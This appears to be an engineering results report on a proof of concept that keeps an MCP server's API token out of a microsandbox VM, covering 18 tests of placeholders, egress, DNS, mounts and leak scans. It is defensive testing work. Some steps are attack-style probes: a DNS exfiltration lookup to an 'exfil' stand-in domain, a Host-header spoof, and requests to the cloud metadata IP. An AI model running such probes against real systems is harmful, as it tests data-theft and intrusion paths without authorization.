---
title: POC - Results of the MCP secrets
status: one run done after two fix rounds, 18 PASS, 0 FAIL
date: 2026-12-20
author: Alexandre
---

# POC - Results of the MCP secrets

> [!NOTE] \
> One run gave 18 PASS, 0 FAIL, 0 PARTIAL and 0 SKIP experimentations. The task `leak-scan` found no test value and no home or tmp path in the results. A fix round of the tests, then two new tests (T17, T18), came before this run (see [section 2](#2-fix-rounds)).
> An MCP server in a `microsandbox` micro-VM used a token that it could not read. The real value reached only the allowed host. Limit: if the allowed host sends the `Authorization` header back in its answer, the VM can read the value (T6). The mounts were read-only and followed the host. A directory mount missed a renamed file for about 5 s (T12). An undeclared name did not reach the upstream resolver of the DNS proxy (T17). `msb` did not write the real value in the scanned state on the host (T18).
> Two blocks are not attributable to the secret mechanism: the untrusted HTTPS port (T7) and the spoofed `Host` header (T5).
> The goal and the limits of the tests are in [README.md](README.md). The tests are in [DESIGN.md](DESIGN.md).

## 1. Context of the run

One run, on one Mac Apple Silicon. The files in `results/mcpsecrets/` are the source of all numbers. The results have no statistics.

| Item | Value |
|---|---|
| Date | 2026-12-20 |
| Host | Mac Apple Silicon (arm64) |
| Runs | 1, with `mise run`: the series, then `leak-scan`, then `cleanup` |
| Duration | 30.83 s for the 18 experimentations (`run.txt`). 34.77 s for the whole `mise run` task, with `leak-scan` and cleanup. |
| Go | 1.27.5 |
| `microsandbox` | 0.8.5 (CLI `msb` and Go SDK) |
| Image of the MCP VM | `alpine:3.21`, with `mcptest` written into it |

The task `leak-scan` printed: `no test value and no home or tmp path in results/mcpsecrets`. This scan covers all files, the summary and the last JSON file included. T16 covers the files that exist when it runs, and not the values of T17 and T18 (see [section 6, T16](#t16---no-leak-in-results)). After the run, the cleanup left no VM and no temporary directory.

## 2. Fix rounds

A fix round of the code came before this run, then two new tests that the review asked for. The tests of the first round (15 PASS, 1 FAIL on T8, then 16 PASS) had weak checks. Some PASS did not prove the claim. The list below gives each change and the earlier PASS that was weak.

| Item | Change | Earlier PASS that was weak |
|---|---|---|
| Secret handling | The program no longer sets the real value in its own environment. A closure goes to `SandboxOptions`. The build dir `lb-ms-bin-*` of `mcptest` is removed right after the build. `mask` also hides `$TMPDIR` and the home dir in the plan and in the logs. | The logs: the home and tmp paths were not masked. |
| T1 | The scan runs on the host, on a dump that the VM sends. The dump has `/proc/cmdline`, `/proc/*/environ`, `/proc/*/cmdline` and the files under 1 MiB in 11 directories, binaries included. The env var must equal the placeholder exactly. | The scan covered less. |
| T2 | The test asserts that the upstream does not get the placeholder. | The record of the placeholder was not checked. |
| T3 | New step `<action>-control-other-reachable`. The answer must be the 403 `secret_policy_denied` for `block` and `block-and-log`. An error of the VM status or of `msb logs` is a FAIL. | A block from the network looked the same as a block from the secret policy. |
| T5 | The second request must get the 403 `secret_policy_denied`. New step `host-header-spoof`. | The second request could fail for another reason. The `Host` header was not tested. |
| T7 | A control with no secret for the plain port and for the untrusted port. The body is logged. | A refusal could come from the network and not from the secret mechanism. |
| T8 | The control `example.com` must give at least 1 address. New step `direct-dns-refused`. | A DNS that did not work at all gave a PASS. UDP 53 to a public resolver was not tested. |
| T10 | The error must contain `read-only`. New step `write-fails-as-root`. | Any write error gave a PASS. Root was not tested. |
| T11 | An error of the uptime is a FAIL. | The `no-restart` check could pass with no data. |
| T12 | New measure `stale-before-ls`. `readdir-refreshes` is measured only if the read before `ls` failed. | `readdir-refreshes` could be 1 with no stale entry to refresh. |
| T13 | New step `file-mount-scope`. The steps `..` and symlink are observations, because the guest resolves them. | These steps could not show a host escape. |
| T14 | The logged return code is the one of `su`. | The code was not the one of `su`. |
| Task `leak-scan` | New. It runs after the program, on all files. | T16 ran before the SDK wrote its own result file and the summary. |
| T17 | New test. The upstream resolver of the DNS proxy is a logging DNS server of the harness (`DNS.Nameservers`). It makes the DNS proof replayable. | T8 counted answer addresses in the VM only. A one-off spike gave the proof about the upstream resolver. |
| T18 | New test. It scans the state of `msb` on the host for the real value and its base64 form. | The secret in the state of `msb` was not tested. |

T17 and T18 run after T16, so T16 does not scan their values. The task `leak-scan` covers them in clear text, not in base64.

Findings of earlier rounds. This run did not check them again:

- A name that is only in `/etc/hosts` gets HTTP 403 from `msb`. The experiment uses `host.microsandbox.internal` and the gateway IP.
- With the `AllowDNS` rule that the loader added at first, the DNS proxy resolved every name. `example.org` had 2 answer addresses (T8 FAIL in the first run). Without this rule, only the names of the domain rules resolve. T17 now tests this with a logging name server.
- `DenyDomainSuffixes` refuses `.` (error `domain name is empty`), so it cannot make an allow list.
- A `$` in a placeholder became `%24` in a query that a URL encoder built. The substitution did not happen. The template now sets the URL-safe placeholder `LB_PH_MCP_API_TOKEN`.
- The first `msb logs` calls found no line about secrets. `msb logs` reads only stdout and stderr by default, so the test uses `--source all --debug`.
- `msb` refuses a bind mount path that goes through a symlink (`/var` is a link to `/private/var` on macOS).
- No mount option of the SDK changes the delay of T12 (`MountOptions` has no cache setting). A spike showed that `echo 2 > /proc/sys/vm/drop_caches` (as root in the VM) also refreshes the directory entry.
- In a trial run, T12 did not read the old token before the rename. Both mounts then saw the new token at once. The test now reads first.
- The list `interceptedPorts: [443, int]` of the template had 2 items, but the program gave 3 ports. The CUE check failed. The list is now `[443, ...int]`.

## 3. Counts

18 PASS, 0 PARTIAL, 0 SKIP, 0 FAIL. T6 and T12 are observations: PASS means that the test recorded the behavior ([result rules](DESIGN.md#101-result-rules)).

## 4. Status of each experimentation

| ID | Name | Domain | Status | Duration (ms) |
|---|---|---|---|---:|
| T1 | placeholder-only | secret | PASS | 2070 |
| T2 | header-to-allowed | secret | PASS | 535 |
| T3 | other-host-blocked | secret | PASS | 7869 |
| T4 | query-and-body | secret | PASS | 984 |
| T5 | redirect | secret | PASS | 527 |
| T6 | reflection | secret | PASS (observation) | 473 |
| T7 | no-tls-identity | secret | PASS | 540 |
| T8 | egress-allow-list | network | PASS | 644 |
| T9 | no-host-access | network | PASS | 481 |
| T10 | mount-readonly | mount | PASS | 543 |
| T11 | update-in-place | mount | PASS | 468 |
| T12 | update-by-rename | mount | PASS (observation) | 5599 |
| T13 | mount-scope | mount | PASS | 612 |
| T14 | permissions | mount | PASS | 1069 |
| T15 | cue-template | cue | PASS | 6 |
| T16 | no-leak-in-results | leak | PASS | 4 |
| T17 | dns-exfiltration | network | PASS | 6717 |
| T18 | secret-at-rest | leak | PASS | 1667 |

## 5. Key measures

| Measure | Value |
|---|---:|
| T6: the real value comes back into the VM (1 = yes) | 1 |
| T7: the control with no secret reached the upstream, plain HTTP (1 = yes) | 1 |
| T7: the control with no secret reached the upstream, untrusted HTTPS (1 = yes) | 0 |
| T11: delay until the new token, single-file mount, in-place write (ms) | 0 |
| T11: delay until the new token, directory mount, in-place write (ms) | 0 |
| T12: single-file mount sees the new token after a rename (1 = yes) | 1 |
| T12: delay, single-file mount (ms) | 0 |
| T12: directory mount sees the new token after a rename (1 = yes) | 1 |
| T12: delay, directory mount (ms) | 5034 |
| T12: the read before `ls` was stale (1 = yes) | 1 |
| T12: a directory listing refreshes the entry (1 = yes) | 1 |
| T3: requests that the other host recorded, three actions | 0 |
| T3: log lines about secrets, `block`, `block-and-log`, `block-and-terminate` | 0, 2, 4 |
| T8: answer addresses of `nslookup example.com`, `example.org`, `example.org` to `1.1.1.1` | 2, 0, 0 |
| T16: test values scanned (with base64) | 42 (84) |
| T17: a marked subdomain of the declared name reached the logging server (1 = yes) | 0 |
| T18: the VM name was found in (files, control, while running) | 5 |
| T18: files scanned while running, skipped over 512 MiB | 1165, 1 |
| T18: files scanned after remove, skipped over 512 MiB | 1151, 0 |

## 6. Results of each test

### T1 - placeholder-only

- The env var in the VM held the placeholder `LB_PH_MCP_API_TOKEN`. The real value has 33 characters.
- The VM sent a dump of 2254303 bytes. The scan on the host found the planted controls first (one in a file, one in `/proc/*/environ`). It did not find the real value.

### T2 - header-to-allowed

- `call` sent the placeholder in the `Authorization` header to the allowed host. The status was 200.
- The allowed host recorded `Bearer <real value>` and not the placeholder. `env` in the VM still returned the placeholder.

### T3 - other-host-blocked

The other host is the gateway IP of the VM. In the three VMs, the control request to the allowed host worked. The control request to the other host with no secret reached it.

| `onViolation` | Answer to the request | State of the VM | Requests that the other host recorded |
|---|---|---|---:|
| `block` | HTTP 403, JSON `{"code":"secret_policy_denied", ..., "message":"Request blocked by secret policy."}` | running | 0 |
| `block-and-log` | The same HTTP 403 | running | 0 |
| `block-and-terminate` | Call error `EOF` | stopped | 0 |

`msb logs <vm> --source all --debug` gave these lines about secrets:

| `onViolation` | Log lines about secrets |
|---|---:|
| `block` | 0 |
| `block-and-log` | 2: two WARN lines of `microsandbox_network::engine::secrets::handler`: "secret violation: placeholder detected where substitution or passthrough is not permitted", with `action=block-and-log` and `secret_env_var=MCP_API_TOKEN` |
| `block-and-terminate` | 4. The log shows the first three. An ERROR line of the same handler (the same text, then "- terminating"). A WARN line of `microsandbox_runtime::runner::vm` ("secret violation requested sandbox termination"). A second ERROR line of the handler. |

- The log lines hold the name of the env var and the placeholder, not the real value.
- `block` leaves no line. The two other actions leave lines.

### T4 - query-and-body

- Default `substitute`: the placeholder (raw) reached the allowed host unchanged in the query and in the body. The real value was not recorded.
- With `substitute: {headers, query, body: true}`: the allowed host recorded the real value in the query and in the body. The header worked in both VMs (control).
- The query built by a URL encoder (`url.Values`) with the URL-safe placeholder: the default VM recorded no real value. The enabled VM recorded the real value.

### T5 - redirect

- The allowed host answered 302 to the other host. `mcptest` sent the same headers again, as a naive client.
- The second request got the answer of `msb`: HTTP 403 `secret_policy_denied`. The other host recorded 0 requests at `/landing`.
- Step `host-header-spoof`: the URL went to the other host with the header `Host: host.microsandbox.internal`. The result was `status=0 error=reset`, and the upstream recorded no real value for this path. The spoof did not get the value. The reset can come from the TLS layer and not from a check of the `Host` header. So this step does not show that `msb` checks the `Host` header.

### T6 - reflection

- Template: `substitute: headerFields: ["authorization"]`.
- Step `other-header-not-substituted`: the placeholder in the `X-Lb-Debug` header was echoed by `/echo`. The real value did not come back into the VM.
- Step `authorization-echo`: the `Authorization` header was echoed. The real value came back into the VM (measure `real-value-reflected` = 1).
- Residual limit: an MCP server can read the real value if the upstream echoes the `Authorization` header itself. `headerFields` limits the places where the proxy substitutes. It does not stop the reflection of the header that carries the value.

### T7 - no-tls-identity

- Control: verified HTTPS to the allowed host gave the real value.
- Plain HTTP: the control with no secret reached the upstream (status 200). The request with the placeholder got HTTP 403 `secret_policy_denied`. The upstream recorded 0 such requests. So the secret policy stopped this request.
- Untrusted HTTPS: the control with no secret got a connection reset. The request with the placeholder got a connection reset too, and the upstream recorded 0 requests. The control is refused as well. So this block is not attributable to the secret mechanism. In this run, the secret policy did not stop it.

### T8 - egress-allow-list

- `https://example.com/` (declared): status 200.
- `https://example.org/` and `https://forbidden.lb.test/`: DNS error.
- `https://1.1.1.1/` and `http://1.1.1.1/`: HTTP 403 from `msb`.
- `nslookup example.com` (control): 2 answer addresses. `nslookup example.org` (not declared): 0 answer addresses.
- `nslookup example.org 1.1.1.1` (direct UDP 53): 0 answer addresses.

### T9 - no-host-access

- A real listener was planted on the Mac, outside the declared port range. The declared upstream worked (control).
- `host.microsandbox.internal` and the gateway IP on the port of the listener, and the gateway on the ports 22, 80 and 443: HTTP 403 from `msb`.
- `10.0.0.1`, `172.16.0.1`, `192.168.1.1` and `169.254.169.254`: HTTP 403 from `msb`.
- `127.0.0.1` in the VM is the loopback of the VM: `refused`. This is not a test of the host.

### T10 - mount-readonly

- The read worked.
- A write from `mcptest` failed with `read-only file system`. The control `id -u` gave 0. In a root shell, `echo x >>` failed with `Read-only file system` (return code 1). `rm -f` failed with `Resource busy` (return code 1).
- After each attempt, the VM read the token unchanged. The host file was the same.

### T11 - update-in-place

- The host wrote a new token in the same file. The VM saw it at the first poll (0 ms) on the single-file mount and on the directory mount. No answer came before the new token. The VM did not restart.

### T12 - update-by-rename

- The VM read the old token on both mounts. Then the host wrote a new token to a temp file and renamed it over the token.
- Single-file mount: the VM saw the new token at once (0 ms).
- Directory mount: the VM answered `no such file or directory` for about 5 s. Then it saw the new token (5034 ms). The listing of the directory after the rename showed one file `token` of 32 bytes.
- Step `readdir-refreshes`: the host renamed a third token over the file. The read before `ls` failed with `No such file or directory` (measure `stale-before-ls` = 1). After `ls` of the directory, the read gave the new token at once (measure `readdir-refreshes` = 1).
- Consequence for the product: mount each credential file alone. A client in a directory mount must list the directory and retry after `ENOENT`.

### T13 - mount-scope

- Single-file mount: `ls -A /run/kube` showed only `token`. The other host files of the same directory were not visible.
- Observations, resolved in the guest: `<mount>/../outside`, a relative symlink and an absolute symlink gave `no such file or directory`. The search of the VM files found no control content. These steps cannot show a host escape.
- The symlinks are visible in the VM, with their target text. The absolute symlink shows a host path. In real use this path can hold the name of the host user.

### T14 - permissions

- The token file was 0600 on the host.
- With `owner: {uid: 65534, gid: 65534}`: the VM showed mode 0600, uid 65534, gid 65534. User `nobody` read the token (`su` return code 0).
- With no `owner` and no `hostPermissions`: mode 0600, uid 0, gid 0. User `nobody` got `Permission denied` (`su` return code 1).

### T15 - cue-template

- The template loaded.
- The loader refused five bad templates with a clear CUE error. The five cases: an unknown key, a literal secret (`from: "<value>"`), a secret with no `allow`, a bad `onViolation` and an unknown key in a mount.
- The plan showed the hosts, the secret name, the source variable, the allowed hosts and the mounts. It showed no value.
- A host variable that was not set was refused.

### T16 - no-leak-in-results

- The scan found the planted control first.
- It looked for 42 test values (84 needles, with base64) in the files of `results/mcpsecrets/` that existed at that time. It found none.
- T16 runs inside the program. The SDK writes its own result file and the summary after it. T16 runs before T17 and T18, so it does not scan their values. The task `leak-scan` covers all files and these values after the run, in clear text and not in base64. It found no test value and no home or tmp path.

### T17 - dns-exfiltration

- The logging DNS server of the harness was the upstream resolver of the DNS proxy (`127.0.0.1`, UDP).
- Control: `nslookup example.com` in the VM gave 1 answer address. The name `example.com` reached the logging server.
- `nslookup lbx-<hex>.exfil.example.net` (undeclared) gave 0 answer addresses. After 3 s, the logging server had seen only `example.com`.
- Observation: `nslookup lbx-<hex>.example.com` (a marked subdomain of the declared name) gave 0 answer addresses. It did not reach the logging server (measure `declared-subdomain-forwarded` = 0).
- So the DNS proxy did not forward a name that the template does not declare. It did not forward a random subdomain of a declared name either, in this run.

### T18 - secret-at-rest

- Control: the base64 form of the value in a temporary file was found.
- The real value reached the allowed host (`use-secret`) before the scans.
- Control: the VM name was in 5 files of the state of `msb`. So the scan reads the state.
- While the VM ran: 1165 files scanned under `$MSB_HOME/{db,run,sandboxes,sandbox-tls,volumes}`, 1 skipped (over 512 MiB). The real value and its base64 form were in none of them.
- After `vm.Remove`: 1151 files scanned, 0 skipped. The value was in none of them.
- Scope: `bin`, `lib`, `cache` and `ssh` were not scanned. The scan shows that the scanned files hold no value. It does not show that no other place on the host holds it.

## 7. Limits of this run

- One run, no statistics. A first round and trial runs came before it.
- One Mac, `microsandbox` 0.8.5. Linux is not run.
- The fake upstream and `mcptest` are test tools. They are not a real MCP server or a real API.
- The mounts simulate a kubeconfig token and `tsh` files with one token file.
- The `store` source is not tested.
- T18 does not scan `bin`, `lib`, `cache` and `ssh` of `$MSB_HOME`. It skipped 1 file over 512 MiB while the VM ran.
- T17 tests UDP DNS from the VM with `nslookup`. The other egress cases and the signing refusal belong to [experiment 09](../09-end-to-end/RESULT.md). IPv6 is not tested, by choice.
- The T12 delay of about 5 s was seen in earlier runs and in this run. The cause is not known.
- The `Host` spoof (T5) and the untrusted HTTPS port (T7) end in a connection reset. This run does not show which layer causes the reset.
- The findings listed in [section 2](#2-fix-rounds) as findings of earlier rounds come from spikes and from earlier runs. They are not steps of the series.
- The limits of the tests by design are in [README.md](README.md#3-scope-and-limits-of-the-tests).

## 8. Points to watch

- **Every name that the MCP must resolve must be in `network.allow`** (T8). This includes `host.microsandbox.internal`. A name that is not in the list does not resolve.
- **A server can read the real value if the upstream echoes the `Authorization` header** (T6). `headerFields` does not stop this.
- **Set a URL-safe placeholder in the template** (T4). With the default `$MSB_...`, a client that URL-encodes the query sends `%24MSB_...`, and the substitution does not happen.
- **After a rename, a directory mount can miss the file for about 5 s** (T12). A listing of the directory refreshes it. The single-file mount follows at once.
- **`block` leaves no log line** (T3). Only `block-and-log` and `block-and-terminate` log the violation. Use `msb logs <vm> --source all --debug`.
- **An absolute symlink in a mounted directory shows a host path in the VM** (T13).
- **A value from the environment is missing after a reboot.** This limit is in [README.md](README.md#3-scope-and-limits-of-the-tests).

## 9. Conclusion

In this run, 18 of 18 experimentations passed. All 10 requirements of the [README](README.md#2-decision-recap) held. The tests showed that:

- The placeholder mechanism holds for the header, the query and the body (T1, T2, T4). It holds also for a query that a URL encoder builds, if the placeholder is URL-safe. The real value reaches only the allowed host.
- A redirect to another host and plain HTTP get no real value (T5, T7). `msb` blocks the request with the 403 `secret_policy_denied`. The secret policy stopped both requests. HTTPS with an untrusted certificate gets no real value too, but the block is not attributable to the secret mechanism.
- A request with a spoofed `Host` header gets no real value (T5). The reset does not show which layer refused it.
- The three violation actions block the request (T3). `block-and-terminate` also stops the VM. `block-and-log` and `block-and-terminate` write log lines with the env var name.
- The VM has no route to the host, except the declared port range (T9).
- The DNS answers only the names in `network.allow`, also for a direct query to `1.1.1.1` (T8). The loader must not add the `AllowDNS` rule. An undeclared name does not reach the upstream resolver of the DNS proxy (T17).
- `msb` did not write the real value in the scanned state on the host, while the VM ran and after its removal (T18).
- Reflection is the known limit (T6). With `headerFields: ["authorization"]`, another header does not carry the real value. An upstream that echoes `Authorization` gives the value back to the VM.
- The mounts are read-only, also for root, and follow the host (T10, T11). A directory mount can miss a file for about 5 s after a rename on the host, until a directory listing (T12). The single-file mount shows only its file (T13).
- The owner of a mount is set in the template (T14). One CUE template describes all this, holds no secret value and is checked (T15). The results hold no secret and no home or tmp path (T16, `leak-scan`).

One run on one Mac is not a measured proof. The data does not cover Linux or a real MCP server.

Next steps (not decisions):

- Test the `store` source, for the case of a reboot.
- Test the places of the host that T18 does not scan (`cache`, `bin`, `lib`).
- Test the path from an agent VM to the MCP VM.
- Test `passthrough`, a wildcard in `allow`, `Authorization: Basic` and HTTP/2.
